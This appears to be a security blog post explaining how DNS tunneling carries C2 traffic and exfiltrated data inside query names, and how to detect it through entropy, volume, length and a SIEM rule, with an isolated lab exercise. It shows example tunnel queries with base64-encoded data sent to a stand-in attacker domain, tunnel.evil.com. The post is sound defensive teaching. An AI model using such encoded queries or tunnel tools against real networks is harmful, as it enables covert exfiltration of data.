---
title: "DNS tunneling: exfiltrating data inside queries, and how to notice"
description: "DNS almost always gets through, even where everything else is blocked. Attackers use it as a covert channel for command-and-control and exfiltration. How tunneling inside DNS works and which signals give it away."
slug: "dns-tunneling-detection"
date: 2026-09-19T09:00:00+02:00
lastmod: 2026-09-19T09:00:00+02:00
categories:
    - Security
    - Networking
tags:
    - Network Security
    - DNS Security
    - Attacks
keywords:
    - DNS tunneling
    - esfiltrazione dati
    - comando e controllo
    - C2
    - rilevamento
image: "cover-en.jpg"
toc: true
math: true
links:
  - title: "SANS — Detecting DNS Tunneling"
    description: "A classic whitepaper on DNS tunneling detection techniques."
    website: https://www.sans.org/white-papers/34152/
  - title: "MITRE ATT&CK — T1071.004 DNS"
    description: "The ATT&CK technique for command-and-control over DNS."
    website: https://attack.mitre.org/techniques/T1071/004/
---

## Why it matters

In the [chapter on DNS security]({{< relref "post/dns-security-dnssec-doh" >}}) we saw how to
protect the integrity and confidentiality of queries. But DNS has another exploitable property:
**it almost always gets through**. Even on networks where every other port is filtered, 53 stays open
because without name resolution nothing works. Attackers turn it into a **covert channel**:
they encode data inside the domain names of queries and send it out as apparently
normal DNS traffic. It is one of the most common ways to do command-and-control (C2) and
to exfiltrate data from an otherwise closed network.

## How data hides in a query

The idea is simple: a DNS name can contain arbitrary text in its subdomains. The attacker
controls the authoritative name server of a domain, say `tunnel.evil.com`, and the malware
on the compromised machine sends data as subdomains:

```text
ZGF0YS1ydWJhdG8.tunnel.evil.com      <- data encoded in base32/64
c2Vzc2lvbi1pZC00Mg.tunnel.evil.com
```

```mermaid
flowchart LR
    M["Compromised host<br/>(malware)"] -->|query:<br/>DATA.tunnel.evil.com| R[Internal resolver]
    R -->|recursive resolution| NS["Authoritative name server<br/>(attacker)"]
    NS -->|answer: data in the TXT record| R
    R --> M
    style NS fill:#fde2e4,stroke:#e63946
```

The query climbs the DNS chain up to the attacker's name server, which **decodes** the data from
the name and replies, often in a `TXT` record, sending commands back. This creates a complete
two-way channel, built entirely out of legitimate DNS. No direct connection,
no suspicious port: just queries.

## The signals that give it away

Tunneling works because it blends in, but it leaves statistical traces. Normal DNS has a
precise profile; the tunnel breaks it:

- **Volume**: a host generating thousands of queries to the same domain is abnormal. A real
  user's DNS is sporadic and varied.
- **Name length**: tunnel subdomains are long (they have to carry data); real names
  are short.
- **Entropy**: encoded data looks random, while legitimate names are pronounceable.
- **Record type**: heavy use of `TXT` or `NULL` towards a single domain is suspicious.

Entropy is the most robust signal. For a name with character frequencies $p_i$, the Shannon
entropy is:

$$
H = -\sum_{i} p_i \log_2 p_i
$$

A subdomain like `www` or `mail` has low entropy; a random base64 string gets close to the
theoretical maximum ($\approx 6$ bits/character for base64). A threshold on the average entropy of
the subdomains per domain almost always separates real traffic from the tunnel.

## Detecting: from statistics to rules

In practice you combine the signals into detection logic, ideally inside the
[SIEM]({{< relref "post/siem-log-correlation" >}}) that already collects DNS logs:

```text {hl_lines=[2,3,4]}
rule: possible DNS tunneling
  WHEN    a host queries the same 2nd-level domain
          more than 100 times in 10 minutes
          AND average subdomain entropy > 3.5 bit/char
          AND average subdomain length > 40 characters
  THEN    alert, ATT&CK technique T1071.004
```

No single criterion is enough: there are legitimate services (antivirus, CDNs) that generate a lot of
queries. It is the **combination** of volume, length and entropy towards a single domain that
singles out the tunnel.

## Direct defences

Besides detection, a few measures reduce the surface:

- **Force an internal resolver**: block outbound port 53 to the internet and make all
  clients use the corporate resolver (which logs and inspects). Without this, tunneling over
  [DoH]({{< relref "post/dns-security-dnssec-doh" >}}) becomes even harder to see,
  because the traffic is encrypted in HTTPS.
- **RPZ (Response Policy Zone)**: block resolution of domains known for tunneling or newly
  registered.
- **Threat intelligence**: lists of known C2 domains, integrated into the resolver.

## Lab

In an isolated test environment (never towards the real internet):

1. Start a lab DNS tunneling tool (e.g. `iodine` or `dnscat2`) between two containerlab
   nodes, with a test domain and a name server you control.
2. Capture the DNS traffic with [Wireshark]({{< relref "post/packet-analysis-wireshark" >}}) and
   look at the long, high-entropy subdomains.
3. Write a script that computes the Shannon entropy of the subdomains from the resolver logs.
4. Tune a threshold that tells the tunnel apart from normal DNS traffic captured in parallel.

{{< rawhtml >}}
<details>
<summary><strong>Question:</strong> if DNS tunneling is so slow and statistically noisy, why do attackers still use it?</summary>
<p>For a reason that beats every drawback: it works where nothing else does. In a segmented
and filtered network (think of an industrial environment or a hostile DMZ) the only thing
allowed out may well be name resolution, because blocking it would break everything. There a C2 channel
over HTTP or a custom port is simply impossible, while DNS gets out. Slowness is not a
problem for C2: commands and small amounts of stolen data (credentials, keys) fit in a few
kilobytes. It is noisy <em>only if someone is looking</em>: on a network that neither inspects nor correlates DNS
logs, the tunnel is invisible precisely because it looks like legitimate traffic. It is the classic case where
detection matters more than prevention: you cannot shut DNS down, but you can notice how it is
being abused.</p>
</details>
{{< /rawhtml >}}

## Conclusion

DNS tunneling exploits the one port almost nobody dares to close, turning queries into a
covert channel for C2 and exfiltration. The defence cannot be to block DNS, but to recognise its
abuse: volume, name length and entropy towards a single domain are the signals, and their
combination, ideally inside a SIEM that correlates, is what tells the tunnel apart from real
traffic. Upstream, a mandatory internal resolver and RPZs reduce the surface. As so often in
DNS security, the key is to look at a protocol that usually nobody looks at.
